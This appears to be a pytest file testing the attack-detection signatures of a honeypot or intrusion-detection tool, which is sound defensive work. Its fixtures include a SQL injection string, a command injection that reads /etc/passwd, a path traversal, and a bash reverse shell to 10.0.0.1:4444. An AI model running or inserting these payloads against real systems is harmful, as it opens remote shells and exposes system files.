from core.eventbus import Event
from detections.signatures import (
    detect_bruteforce,
    detect_command_injection,
    detect_directory_bruteforce,
    detect_ftp_anonymous,
    detect_path_traversal,
    detect_port_scan_like,
    detect_reverse_shell,
    detect_sql_injection,
    detect_tool_fingerprint,
)


def make_event(event_type: str, service: str = "http", **data) -> Event:
    return Event(event_type=event_type, service=service, source_ip="203.0.113.5", session_id="s1", data=data)


def test_sql_injection_detected():
    event = make_event("http_request", path="/login", query={"id": ["1' OR '1'='1"]})
    det = detect_sql_injection(event, {})
    assert det is not None
    assert det.signature_name == "sql_injection"


def test_sql_injection_not_flagged_on_benign_input():
    event = make_event("http_request", path="/search", query={"q": ["running shoes"]})
    assert detect_sql_injection(event, {}) is None


def test_command_injection_detected():
    event = make_event("http_request", path="/ping", query={"host": ["8.8.8.8; cat /etc/passwd"]})
    det = detect_command_injection(event, {})
    assert det is not None
    assert det.signature_name == "command_injection"


def test_path_traversal_detected():
    event = make_event("http_request", path="/download", query={"file": ["../../../../etc/passwd"]})
    det = detect_path_traversal(event, {})
    assert det is not None


def test_reverse_shell_detected():
    event = make_event("command", service="ssh", command="bash -i >& /dev/tcp/10.0.0.1/4444 0>&1")
    det = detect_reverse_shell(event, {})
    assert det is not None
    assert det.signature_name == "reverse_shell"


def test_tool_fingerprint_nmap():
    event = make_event("http_request", user_agent="Mozilla/5.0 Nmap Scripting Engine")
    det = detect_tool_fingerprint(event, {})
    assert det is not None
    assert det.signature_name == "recon_tool_nmap"


def test_tool_fingerprint_curl_not_flagged():
    event = make_event("http_request", user_agent="curl/8.4.0")
    assert detect_tool_fingerprint(event, {}) is None


def test_bruteforce_escalates_with_failed_attempts():
    event = make_event("auth_attempt", service="ssh", username="root", password="123456", success=False)
    low = detect_bruteforce(event, {"recent_failed_logins": 3})
    assert low is None  # below the 5-attempt "bruteforce_login" floor

    medium = detect_bruteforce(event, {"recent_failed_logins": 6})
    assert medium is not None
    assert medium.signature_name == "bruteforce_login"

    high = detect_bruteforce(event, {"recent_failed_logins": 25})
    assert high is not None
    assert high.signature_name == "credential_stuffing"


def test_bruteforce_ignores_successful_login():
    event = make_event("auth_attempt", service="ssh", username="root", password="correct", success=True)
    assert detect_bruteforce(event, {"recent_failed_logins": 25}) is None


def test_port_scan_like_requires_multiple_services():
    event = make_event("connection", service="ftp")
    assert detect_port_scan_like(event, {"services_touched": 1}) is None
    det = detect_port_scan_like(event, {"services_touched": 3})
    assert det is not None
    assert det.signature_name == "port_scan"


def test_directory_bruteforce_threshold():
    event = make_event("http_request", path="/admin/config.php")
    assert detect_directory_bruteforce(event, {"http_requests_in_window": 4}) is None
    det = detect_directory_bruteforce(event, {"http_requests_in_window": 20})
    assert det is not None


def test_ftp_anonymous_login_flagged():
    event = make_event("auth_attempt", service="ftp", username="anonymous", password="guest@")
    det = detect_ftp_anonymous(event, {})
    assert det is not None
    assert det.signature_name == "ftp_anonymous_login"
